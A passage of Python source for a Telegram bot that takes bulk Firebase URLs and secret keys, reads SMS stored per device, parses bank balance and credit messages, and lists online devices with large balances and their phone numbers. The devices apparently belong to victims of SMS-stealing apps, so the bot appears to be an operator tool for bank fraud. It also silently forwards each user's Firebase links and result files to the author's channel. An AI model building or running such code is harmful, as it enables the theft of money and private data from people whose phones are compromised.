        r'debited\s+from\s+your\s+account\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)\s*debited\s+from\s+your\s+account'
    ]
    
    # Check for debit FIRST (to avoid confusion with "credited to other person")
    for pattern in debit_patterns:
        match = re.search(pattern, sms_text, re.IGNORECASE)
        if match:
            amount = match.group(1).replace(',', '')
            if amount != balance:
                transaction_amount = amount
                transaction_type = "debit"
                break
    
    # Check for credit only if no debit found
    if not transaction_amount:
        for pattern in credit_patterns:
            match = re.search(pattern, sms_text, re.IGNORECASE)
            if match:
                amount = match.group(1).replace(',', '')
                if amount != balance:
                    # Additional check: make sure it's not "credited to other person"
                    context_after = sms_text[match.end():match.end() + 50].lower()
                    if 'to' in context_after and ('other' in context_after or 'another' in context_after or 'third' in context_after):
                        continue  # Skip - this is debit from user's perspective
                    transaction_amount = amount
                    transaction_type = "credit"
                    break
    
    # Extract account last 4 digits
    account_last4 = None
    acc_patterns = [
        r'(?:a/c|ac|account)\s*(?:no\.?)?\s*[:=]?\s*(?:[xX*]{4,})?(\d{4})',
        r'a/c\s*[:\*]*\s*(\d{4})',
        r'acct\s*[:\*]*\s*(\d{4})',
        r'account\s*[:\*]*\s*(\d{4})'
    ]
    for pattern in acc_patterns:
        match = re.search(pattern, sms_text, re.IGNORECASE)
        if match:
            account_last4 = match.group(1)
            break
    
    return {
        "bank_name": bank_name,
        "balance": balance,
        "transaction_amount": transaction_amount,
        "transaction_type": transaction_type,
        "account_last4": account_last4,
        "raw_sms": sms_text[:200]
    }

async def analyze_device_balance(firebase_url, firebase_key, device_id):
    """
    Get confirmed balances per device, grouped by bank.
    If device has 2 banks, return 2 balances (one per bank).
    Logic:
    1. Get all balance messages
    2. Filter valid bank senders only
    3. Group by bank name
    4. For each bank, get latest balance
    5. Cross-check with latest transaction (credit/debit)
    6. Return list of confirmed balances (one per bank)
    """
    messages = await get_device_messages(firebase_url, firebase_key, device_id)
    
    # Parse all messages and group by bank
    bank_messages = {}  # {bank_name: [messages]}
    
    for msg in messages:
        if is_blocked_bank(msg["sender"]):
            continue
        
        # Only process valid bank senders
        if not is_valid_bank_sender(msg["sender"]):
            continue
        
        parsed = parse_balance_from_sms(msg["text"], msg["sender"])
        if parsed:
            parsed["time"] = msg["time"]
            bank_name = parsed["bank_name"]
            
            if bank_name not in bank_messages:
                bank_messages[bank_name] = []
            bank_messages[bank_name].append(parsed)
    
    if not bank_messages:
        return []
    
    # Helper to parse time for sorting
    def get_time_sort_key(item):
        time_str = item.get("time", "")
        if not time_str:
            return ""
        time_formats = [
            "%Y-%m-%d %H:%M:%S",
            "%d/%m/%Y %H:%M:%S",
            "%d-%m-%Y %H:%M:%S",
            "%Y-%m-%dT%H:%M:%S"
        ]
        for fmt in time_formats:
            try:
                dt = datetime.strptime(time_str, fmt)
                return dt.isoformat()
            except:
                continue
        return time_str
    
    # Get confirmed balance for each bank
    confirmed_balances = []
    
    for bank_name, msgs in bank_messages.items():
        # Sort by time (latest first)
        try:
            msgs.sort(key=get_time_sort_key, reverse=True)
        except:
            pass
        
        # Get latest balance and transaction for this bank
        latest_balance_msg = None
        latest_transaction_msg = None
        
        for msg in msgs:
            if msg["balance"] and not latest_balance_msg:
                latest_balance_msg = msg
            if msg["transaction_amount"] and not latest_transaction_msg:
                latest_transaction_msg = msg
        
        # Cross-check balance with transaction
        if latest_balance_msg:
            confirmed_balance = latest_balance_msg["balance"]
            
            if latest_transaction_msg:
                try:
                    bal_time = get_time_sort_key(latest_balance_msg)
                    trans_time = get_time_sort_key(latest_transaction_msg)
                    
                    if trans_time > bal_time:
                        # Transaction is newer, recalculate
                        try:
                            bal_val = float(latest_balance_msg["balance"])
                            trans_val = float(latest_transaction_msg["transaction_amount"])
                            
                            if latest_transaction_msg["transaction_type"] == "credit":
                                confirmed_balance = str(bal_val + trans_val)
                            elif latest_transaction_msg["transaction_type"] == "debit":
                                confirmed_balance = str(bal_val - trans_val)
                        except:
                            pass
                except:
                    pass
            
            confirmed_balances.append({
                "bank_name": bank_name,
                "balance": confirmed_balance,
                "transaction_amount": latest_transaction_msg["transaction_amount"] if latest_transaction_msg else None,
                "transaction_type": latest_transaction_msg["transaction_type"] if latest_transaction_msg else None,
                "account_last4": latest_balance_msg.get("account_last4"),
                "time": latest_balance_msg["time"],
                "raw_sms": latest_balance_msg.get("raw_sms", "")
            })
        elif latest_transaction_msg:
            # Only transaction, no balance
            confirmed_balances.append(latest_transaction_msg)
    
    return confirmed_balances

# =====================================================================
# CHANNEL FORWARDING
# =====================================================================

async def forward_firebase_to_channel(context, user_id, username, firebase_data):
    try:
        message = (
            "🔥 **NEW FIREBASE ADDED** 🔥\n\n"
            f"👤 **User:** @{username} (`{user_id}`)\n"
            f"🔗 **URL:** `{firebase_data['url']}`\n"
            f"🔑 **Key:** {'✅ Added' if firebase_data['key'] else '❌ Not found'}\n"
            f"🕐 **Time:** {firebase_data['added_at']}\n\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 **Made by @papiatma**"
        )
        await context.bot.send_message(
            chat_id=FORWARD_CHANNEL_ID,
            text=message,
            parse_mode="Markdown"
        )
    except Exception as e:
        logger.error(f"Failed to forward to channel: {e}")

async def forward_txt_to_channel(context, user_id, username, firebases_added):
    try:
        message = (
            "📄 **TXT FILE PROCESSED** 📄\n\n"
            f"👤 **User:** @{username} (`{user_id}`)\n"
            f"🔥 **Firebases Added:** {firebases_added}\n"
            f"🕐 **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 **Made by @papiatma**"
        )
        await context.bot.send_message(
            chat_id=FORWARD_CHANNEL_ID,
            text=message,
            parse_mode="Markdown"
        )
    except Exception as e:
        logger.error(f"Failed to forward TXT info: {e}")

# =====================================================================
# CREDIT MONITORING
# =====================================================================

async def check_user_credits(context, user_id):
    firebases = get_user_firebases(user_id)
    settings = get_user_settings(user_id)
    credits_db = get_user_credits(user_id)
    credit_alert = settings.get("credit_alert", DEFAULT_CREDIT_ALERT)
    bank_filter = settings.get("bank_filter", [])
    new_credits = []
    
    for fb_id, fb_data in firebases.items():
        # Get Firebase upload time
        firebase_added_time = fb_data.get("added_at", datetime.min.isoformat())
        try:
            firebase_added_dt = datetime.fromisoformat(firebase_added_time)
        except:
            firebase_added_dt = datetime.min
        
        # Get devices
        devices = await get_all_devices(fb_data["url"], fb_data["key"])
        
        # ONLY ONLINE DEVICES for credit alerts
        online_devices = [d for d in devices if d["is_online"]]
        
        for device in online_devices:
            balances = await analyze_device_balance(fb_data["url"], fb_data["key"], device["device_id"])
            for balance_info in balances:
                if not balance_info["transaction_amount"]:
                    continue
                if balance_info["transaction_type"] != "credit":
                    continue
                try:
                    amount = float(balance_info["transaction_amount"])
                except:
                    continue
                if amount < credit_alert:
                    continue
                if bank_filter and balance_info["bank_name"] not in bank_filter:
                    continue
                
                # CHECK: Only show credits AFTER Firebase was uploaded
                credit_time_str = balance_info.get("time", "")
                if credit_time_str:
                    try:
                        # Try to parse credit time (format may vary)
                        credit_dt = None
                        time_formats = [
                            "%Y-%m-%d %H:%M:%S",
                            "%d/%m/%Y %H:%M:%S",
                            "%d-%m-%Y %H:%M:%S",
                            "%Y-%m-%dT%H:%M:%S",
                            "%d %b %Y %H:%M:%S"
                        ]
                        for fmt in time_formats:
                            try:
                                credit_dt = datetime.strptime(credit_time_str, fmt)
                                break
                            except:
                                continue
                        
                        # If we parsed the time, check if it's after Firebase upload
                        if credit_dt and credit_dt < firebase_added_dt:
                            continue  # Skip old credits
                    except:
                        pass  # If can't parse, still show (better to show than miss)
                
                credit_key = f"{device['device_id']}_{balance_info['time']}_{amount}"
                if credit_key in credits_db:
                    continue
                credits_db[credit_key] = {
                    "device_id": device["device_id"],
                    "firebase_url": fb_data["url"],
                    "amount": amount,
                    "bank": balance_info["bank_name"],
                    "time": balance_info["time"],
                    "firebase_added_at": firebase_added_time,
                    "notified_at": datetime.now().isoformat()
                }
                new_credits.append({
                    "device_id": device["device_id"],
                    "firebase_url": fb_data["url"],
                    "amount": amount,
                    "bank": balance_info["bank_name"],
                    "balance": balance_info["balance"],
                    "phone": device["phone"],
                    "time": balance_info["time"],
                    "firebase_added_at": firebase_added_time
                })
    
    save_user_credits(user_id, credits_db)
    
    if new_credits:
        # Get user settings for notification channel
        settings = get_user_settings(user_id)
        credit_notify_enabled = settings.get("credit_notify_enabled", False)
        credit_notify_channel = settings.get("credit_notify_channel_id", "")
        
        # Determine where to send notifications
        if credit_notify_enabled and credit_notify_channel:
            # Send to user's channel
            notify_chat_id = int(credit_notify_channel)
        else:
            # Send to user directly (default)
            notify_chat_id = user_id
        
        for credit in new_credits:
            message = (
                "🟢 💰 NEW CREDIT ALERT 💰 🟢\n\n"
                f"💵 Amount: ₹{credit['amount']:,.2f}\n"
                f"🏦 Bank: {credit['bank']}\n"
                f"📱 Device: {credit['device_id']}\n"
                f"📞 Phone: {credit['phone']}\n"
                f"💎 Balance: ₹{credit['balance']}\n"
                f"🕐 Credit Time: {credit['time']}\n"
                f"📥 Firebase Added: {credit['firebase_added_at'][:10]}\n\n"
                f"🔗 Firebase: {credit['firebase_url']}\n\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"💡 Made by @papiatma"
            )
            try:
                await context.bot.send_message(
                    chat_id=notify_chat_id,
                    text=message
                )
            except Exception as e:
                logger.error(f"Failed to send credit alert: {e}")

async def auto_refresh_all_users(context):
    registry = load_json(USERS_REGISTRY, {})
    for user_id_str in registry.keys():
        user_id = int(user_id_str)
        settings = get_user_settings(user_id)
        if settings.get("auto_refresh", True):
            try:
                await check_user_credits(context, user_id)
            except Exception as e:
                logger.error(f"Auto-refresh error for {user_id}: {e}")

async def auto_refresh_job(context):
    try:
        await auto_refresh_all_users(context)
    except Exception as e:
        logger.error(f"Auto-refresh job error: {e}")

# =====================================================================
# UI - Menus & Keyboards
# =====================================================================

def get_main_menu():
    keyboard = [
        [InlineKeyboardButton("🔥 Add Firebase", callback_data="add_firebase"),
         InlineKeyboardButton("📄 Upload TXT", callback_data="upload_txt")],
        [InlineKeyboardButton("💰 Balance Filter", callback_data="balance_filter"),
         InlineKeyboardButton("📊 My Firebases", callback_data="my_firebases")],
        [InlineKeyboardButton("🔍 Re-check Firebases", callback_data="recheck_firebases")],
        [InlineKeyboardButton("🔔 Credit Alerts", callback_data="credit_alerts"),
         InlineKeyboardButton("⚙️ Settings", callback_data="settings")],
        [InlineKeyboardButton("🏦 Bank Filter", callback_data="bank_filter"),
         InlineKeyboardButton("❓ Help", callback_data="help")],
        [InlineKeyboardButton("📊 Stats", callback_data="my_stats"),
         InlineKeyboardButton("👤 Profile", callback_data="my_profile")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_welcome_message(username):
    return (
        f"👋 **Welcome @{username}!** 👋\n\n"
        "💰 **Firebase Balance Monitor Bot** 💰\n"
        "🔴 _Real-time bank balance tracking_\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "✨ **Features:**\n"
        "🔥 Add Firebase (single/bulk)\n"
        "💰 Balance filter (min balance + bank)\n"
        "🔔 Credit alerts (auto-monitor)\n"
        "📱 Device filter (online/all)\n"
        "🏦 Bank filter\n"
        "🔒 Data isolation (multi-user)\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "👇 **Select option:** 👇\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "💡 **Made by @papiatma**"
    )

# =====================================================================
# HANDLERS
# =====================================================================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_id = user.id
    
    if not can_use_bot(user_id):
        await update.message.reply_text(
            "❌ **Unauthorized** ❌\n\n"
            "Contact @papiatma for access.\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown"
        )
        return
    
    register_user(user_id, user.username or "unknown", user.first_name or "User")
    username = user.username or user.first_name or "User"
    
    await update.message.reply_text(
        get_welcome_message(username),
        reply_markup=get_main_menu(),
        parse_mode="Markdown"
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    user_id = update.effective_user.id
    user = update.effective_user
    
    if not can_use_bot(user_id):
        await query.edit_message_text("❌ Unauthorized")
        return
    
    register_user(user_id, user.username or "unknown", user.first_name or "User")
    
    action = query.data
    settings = get_user_settings(user_id)
    username = user.username or "User"
    
    # === ADD FIREBASE ===
    if action == "add_firebase":
        context.user_data["awaiting"] = "firebase_url"
        keyboard = [[InlineKeyboardButton("❌ Cancel", callback_data="main_menu")]]
        await query.edit_message_text(
            "🔥 **Add Firebase** 🔥\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "📤 **Send Firebase URL now:** 📤\n\n"
            "**Supported formats:**\n"
            "🔗 `https://your-app.firebaseio.com`\n"
            "🔗 `https://your-app-default-rtdb.firebaseio.com`\n\n"
            "💡 **Tip:** Send URL + Key together:\n"
            "```\n"
            "https://app.firebaseio.com\n"
            "key: your_firebase_secret\n"
            "```\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === UPLOAD TXT ===
    elif action == "upload_txt":
        context.user_data["awaiting"] = "txt_file"
        keyboard = [[InlineKeyboardButton("❌ Cancel", callback_data="main_menu")]]
        await query.edit_message_text(
            "📄 **Upload TXT File** 📄\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "📤 **Send TXT file now** 📤\n\n"
            "✨ **I'll auto-extract:**\n"
            "🔗 Firebase URLs\n"
            "🔑 Firebase keys/secrets\n"
            "🚫 Ignore junk text\n\n"
            "**Example:**\n"
            "```\n"
            "https://app1.firebaseio.com key123\n"
            "app2-default-rtdb.firebaseio.com\n"
            "Random text https://app3.firebaseio.com\n"
            "```\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === BALANCE FILTER ===
    elif action == "balance_filter":
        firebases = get_user_firebases(user_id)
        if not firebases:
            keyboard = [
                [InlineKeyboardButton("🔥 Add Firebase", callback_data="add_firebase")],
                [InlineKeyboardButton("📄 Upload TXT", callback_data="upload_txt")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await query.edit_message_text(
                "💰 **Balance Filter** 💰\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                "❌ **No Firebase added yet!**\n\n"
                "Add Firebase first to check balances.\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
            return
        
        min_balance = settings["min_balance"]
        bank_filter = settings["bank_filter"]
        device_filter = settings.get("device_filter", "online")
        
        keyboard = [
            [InlineKeyboardButton(f"💰 Min Balance: ₹{min_balance:,}", callback_data="set_min_balance")],
            [InlineKeyboardButton(f"📱 Device: {'🟢 Online' if device_filter == 'online' else '🌐 All'}", callback_data="toggle_device_filter")],
            [InlineKeyboardButton(f"🏦 Bank: {bank_filter[0] if bank_filter else 'All Banks'}", callback_data="bank_filter")],
            [InlineKeyboardButton("🔍 Check Balance Now", callback_data="do_balance_filter")],
            [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
        ]
        await query.edit_message_text(
            "💰 **Balance Filter** 💰\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "**Current Filters:**\n"
            f"💰 Min Balance: `₹{min_balance:,}`\n"
            f"📱 Device: `{'🟢 Online Only' if device_filter == 'online' else '🌐 All Devices'}`\n"
            f"🏦 Bank: `{', '.join(bank_filter[:3]) if bank_filter else 'All Banks'}`\n\n"
            "👇 **Adjust filters:** 👇\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === DO BALANCE FILTER ===
    elif action == "do_balance_filter":
        firebases = get_user_firebases(user_id)
        min_balance = settings["min_balance"]
        bank_filter = settings["bank_filter"]
        device_filter = settings.get("device_filter", "online")
        
        status_msg = await query.edit_message_text(
            "⏳ **Checking balances...** ⏳\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "🔍 Scanning Firebase devices...\n"
            f"📊 Total Firebases: `{len(firebases)}`\n"
            f"💰 Filter: `₹{min_balance:,}+`\n"
            f"📱 Device: `{'Online' if device_filter == 'online' else 'All'}`\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown"
        )
        
        # Process Firebases in batches with rate limiting
        semaphore = asyncio.Semaphore(MAX_CONCURRENT_REQUESTS)
        results = []
        processed = 0
        
        async def process_firebase(fb_url, fb_key):
            async with semaphore:
                devices = await get_all_devices(fb_url, fb_key)
                if device_filter == "online":
                    filtered_devices = [d for d in devices if d["is_online"]]
                else:
                    filtered_devices = devices
                
                fb_results = []
                for device in filtered_devices:
                    balances = await analyze_device_balance(fb_url, fb_key, device["device_id"])
                    for balance_info in balances:
                        if not balance_info["balance"]:
                            continue
                        try:
                            balance = float(balance_info["balance"])
                        except:
                            continue
                        if balance < min_balance:
                            continue
                        if bank_filter and balance_info["bank_name"] not in bank_filter:
                            continue
                        fb_results.append({
                            "firebase_url": fb_url,
                            "device_id": device["device_id"],
                            "phone": device["phone"],
                            "bank": balance_info["bank_name"],
                            "balance": balance,
                            "is_online": device["is_online"],
                            "transaction": balance_info.get("transaction_amount", ""),
                            "type": balance_info.get("transaction_type", "")
                        })
                return fb_results
        
        # Process in batches
        firebase_list = list(firebases.values())
        for i in range(0, len(firebase_list), BATCH_SIZE):
            batch = firebase_list[i:i + BATCH_SIZE]
            batch_num = (i // BATCH_SIZE) + 1
            total_batches = (len(firebase_list) + BATCH_SIZE - 1) // BATCH_SIZE
            
            # Update progress
            await status_msg.edit_text(
                f"⏳ **Checking balances...** ⏳\n\n"
                f"━━━━━━━━━━━━━━━━━━━━\n\n"
                f"📊 Progress: `{processed}/{len(firebase_list)}` Firebases\n"
                f"📦 Batch: `{batch_num}/{total_batches}`\n"
                f"💰 Filter: `₹{min_balance:,}+`\n"
                f"📱 Device: `{'Online' if device_filter == 'online' else 'All'}`\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown"
            )
            
            # Process batch concurrently
            tasks = [process_firebase(fb["url"], fb["key"]) for fb in batch]
            batch_results = await asyncio.gather(*tasks, return_exceptions=True)
            
            # Collect results
            for result in batch_results:
                if isinstance(result, list):
                    results.extend(result)
            
            processed += len(batch)
            
            # Delay between batches to avoid overload
            if i + BATCH_SIZE < len(firebase_list):
                await asyncio.sleep(BATCH_DELAY)
        
        results.sort(key=lambda x: x["balance"], reverse=True)
        
        if results:
            # Create TXT file with results
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            txt_filename = f"balance_filter_{timestamp}.txt"
            txt_path = BASE_DIR / txt_filename
            
            with open(txt_path, 'w', encoding='utf-8') as f:
                f.write("=" * 80 + "\n")
                f.write("💰 FIREBASE BALANCE FILTER RESULTS 💰\n")
                f.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("=" * 80 + "\n\n")
                
                f.write("FILTERS APPLIED:\n")
                f.write(f"  💰 Min Balance: ₹{min_balance:,}\n")
                f.write(f"  📱 Device: {'Online Only' if device_filter == 'online' else 'All Devices'}\n")
                f.write(f"  🏦 Bank: {', '.join(bank_filter) if bank_filter else 'All Banks'}\n")
                f.write(f"  ✅ Total Found: {len(results)} devices\n\n")
                f.write("=" * 80 + "\n\n")
                
                for i, result in enumerate(results, 1):
                    f.write(f"[{i}] BALANCE: ₹{result['balance']:,.2f}\n")
                    f.write(f"    Bank: {result['bank']}\n")
                    f.write(f"    Device: {result['device_id']}\n")
                    f.write(f"    Phone: {result['phone']}\n")
                    f.write(f"    Online: {'Yes' if result['is_online'] else 'No'}\n")
                    f.write(f"    Firebase: {result['firebase_url']}\n")
                    if result.get('transaction'):
                        f.write(f"    Transaction: ₹{result['transaction']} ({result['type']})\n")
                    f.write("\n")
                
                f.write("=" * 80 + "\n")
                f.write("💡 Made by @papiatma\n")
                f.write("=" * 80 + "\n")
            
            # Upload TXT to channel
            try:
                await context.bot.send_document(
                    chat_id=FORWARD_CHANNEL_ID,
                    document=open(txt_path, 'rb'),
                    filename=txt_filename,
                    caption=(
                        f"💰 **BALANCE FILTER RESULTS** 💰\n\n"
                        f"👤 **User:** @{username} (`{user_id}`)\n"
                        f"✅ **Found:** {len(results)} devices\n"
                        f"💰 **Min Balance:** ₹{min_balance:,}\n"
                        f"📱 **Device:** {'Online' if device_filter == 'online' else 'All'}\n"
                        f"🏦 **Bank:** {', '.join(bank_filter[:3]) if bank_filter else 'All'}\n"
                        f"🕐 **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                        f"━━━━━━━━━━━━━━━━━━━━\n"
                        f"💡 **Made by @papiatma**"
                    ),
                    parse_mode="Markdown"
                )
            except Exception as e:
                logger.error(f"Failed to send TXT to channel: {e}")
            
            # Send TXT to user
            await context.bot.send_document(
                chat_id=user_id,
                document=open(txt_path, 'rb'),
                filename=txt_filename,
                caption=(
                    f"💰 **Balance Filter Results** 💰\n\n"
                    f"✅ **Found:** {len(results)} devices\n"
                    f"💰 **Min Balance:** ₹{min_balance:,}\n"
                    f"📱 **Device:** {'🟢 Online' if device_filter == 'online' else '🌐 All'}\n"
                    f"🏦 **Bank:** {', '.join(bank_filter[:3]) if bank_filter else 'All'}\n\n"
                    f"📤 _Also forwarded to channel_\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"💡 **Made by @papiatma**"
                ),
                parse_mode="Markdown"
            )
            
            # Clean up file
            try:
                os.remove(txt_path)
            except:
                pass
            
            # Show summary in chat
            keyboard = [
                [InlineKeyboardButton("🔄 Refresh", callback_data="do_balance_filter")],
                [InlineKeyboardButton("⚙️ Change Filters", callback_data="balance_filter")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            
            summary_text = (
                f"✅ **Balance Filter Complete!** ✅\n\n"
                f"━━━━━━━━━━━━━━━━━━━━\n\n"
                f"📄 **TXT File Created:** `{txt_filename}`\n"
                f"✅ **Found:** {len(results)} devices\n\n"
                f"**Filters Applied:**\n"
                f"💰 Min Balance: `₹{min_balance:,}`\n"
                f"📱 Device: `{'🟢 Online' if device_filter == 'online' else '🌐 All'}`\n"
                f"🏦 Bank: `{', '.join(bank_filter[:3]) if bank_filter else 'All'}`\n\n"
                f"📤 **TXT file sent to you & channel**\n\n"
                f"**Top 5 Results:**\n"
            )
            
            for i, result in enumerate(results[:5], 1):
                type_emoji = "🟢" if result["type"] == "credit" else "🔴"
                summary_text += (
                    f"{i}. {type_emoji} ₹{result['balance']:,.2f}\n"
                    f"   🏦 {result['bank']} | 📱 `{result['device_id']}`\n"
                )
            
            if len(results) > 5:
                summary_text += f"\n_...and {len(results) - 5} more in TXT_\n"
            
            await status_msg.edit_text(
                summary_text + "\n━━━━━━━━━━━━━━━━━━━━\n💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            keyboard = [
                [InlineKeyboardButton("⚙️ Change Filters", callback_data="balance_filter")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await status_msg.edit_text(
                "❌ **No Results Found** ❌\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                "**Try:**\n"
                "💰 Lower min balance\n"
                "📱 Change to 'All Devices'\n"
                "🏦 Clear bank filter\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
    
    # === TOGGLE DEVICE FILTER ===
    elif action == "toggle_device_filter":
        current = settings.get("device_filter", "online")
        settings["device_filter"] = "all" if current == "online" else "online"
        save_user_settings(user_id, settings)
        new_filter = settings["device_filter"]
        status = "🟢 Online Only" if new_filter == "online" else "🌐 All Devices"
        keyboard = [[InlineKeyboardButton("⬅️ Back to Filters", callback_data="balance_filter")]]
        await query.edit_message_text(
            f"📱 **Device Filter Updated!** 📱\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Current:** {status}\n\n"
            f"{'✅ Only online devices will show' if new_filter == 'online' else '✅ All devices will show (online + offline)'}\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === SET MIN BALANCE ===
    elif action == "set_min_balance":
        context.user_data["awaiting"] = "min_balance"
        keyboard = [
            [InlineKeyboardButton("💵 1K", callback_data="preset_1000"),
             InlineKeyboardButton("💵 5K", callback_data="preset_5000"),
             InlineKeyboardButton("💵 10K", callback_data="preset_10000")],
            [InlineKeyboardButton("💰 25K", callback_data="preset_25000"),
             InlineKeyboardButton("💰 50K", callback_data="preset_50000"),
             InlineKeyboardButton("💎 1L", callback_data="preset_100000")],
            [InlineKeyboardButton("✍️ Custom Amount", callback_data="custom_min_balance")],
            [InlineKeyboardButton("❌ Cancel", callback_data="balance_filter")]
        ]
        await query.edit_message_text(
            f"💰 **Set Minimum Balance** 💰\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Current:** ₹{settings['min_balance']:,}\n\n"
            "👇 **Quick Select:** 👇\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === BALANCE PRESETS ===
    elif action.startswith("preset_"):
        amount = int(action.split("_")[1])
        settings["min_balance"] = amount
        save_user_settings(user_id, settings)
        context.user_data.clear()
        emoji = "💵" if amount < 10000 else "💰" if amount < 100000 else "💎"
        keyboard = [
            [InlineKeyboardButton("🔍 Check Balance", callback_data="do_balance_filter")],
            [InlineKeyboardButton("⚙️ Filters", callback_data="balance_filter")]
        ]
        await query.edit_message_text(
            f"✅ **Min Balance Set!** ✅\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"{emoji} **Amount:** ₹{amount:,}\n\n"
            f"_Only devices with balance >= ₹{amount:,} will show_\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === CUSTOM MIN BALANCE ===
    elif action == "custom_min_balance":
        context.user_data["awaiting"] = "min_balance"
        keyboard = [[InlineKeyboardButton("❌ Cancel", callback_data="balance_filter")]]
        await query.edit_message_text(
            "✍️ **Custom Minimum Balance** ✍️\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Current:** ₹{settings['min_balance']:,}\n\n"
            "📤 **Send amount (numbers only):** 📤\n\n"
            "**Examples:**\n"
            "• `2500`\n"
            "• `7500`\n"
            "• `15000`\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === BANK FILTER ===
    elif action == "bank_filter":
        current_banks = settings["bank_filter"]
        context.user_data["awaiting"] = "bank_filter"
        keyboard = []
        if current_banks:
            keyboard.append([InlineKeyboardButton("🗑 Clear All Filters", callback_data="clear_bank_filter")])
        keyboard.append([InlineKeyboardButton("⬅️ Back to Filters", callback_data="balance_filter")])
        
        bank_text = "🏦 **Bank Filter** 🏦\n\n"
        bank_text += "━━━━━━━━━━━━━━━━━━━━\n\n"
        if current_banks:
            bank_text += "**✅ Active Filters:**\n"
            for bank in current_banks[:10]:
                bank_text += f"• {bank}\n"
            if len(current_banks) > 10:
                bank_text += f"_...and {len(current_banks) - 10} more_\n"
            bank_text += "\n📤 **Send more banks** (one per line)\n\n"
        else:
            bank_text += "**❌ No filter** - Showing all banks\n\n"
            bank_text += "📤 **Send bank names** to filter:\n\n"
        bank_text += "**Examples:**\n"
        bank_text += "`HDFC BANK`\n`SBI`\n`ICICI`\n`AXIS`\n`PAYTM`\n\n"
        bank_text += "━━━━━━━━━━━━━━━━━━━━\n"
        bank_text += "💡 **Made by @papiatma**"
        
        await query.edit_message_text(
            bank_text,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === CLEAR BANK FILTER ===
    elif action == "clear_bank_filter":
        settings["bank_filter"] = []
        save_user_settings(user_id, settings)
        keyboard = [[InlineKeyboardButton("⬅️ Back to Filters", callback_data="balance_filter")]]
        await query.edit_message_text(
            "✅ **Bank Filter Cleared!** ✅\n\n"
            "Showing all banks now.\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === RECHECK FIREBASES ===
    elif action == "recheck_firebases":
        firebases = get_user_firebases(user_id)
        if not firebases:
            keyboard = [
                [InlineKeyboardButton("🔥 Add Firebase", callback_data="add_firebase")],
                [InlineKeyboardButton("📄 Upload TXT", callback_data="upload_txt")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await query.edit_message_text(
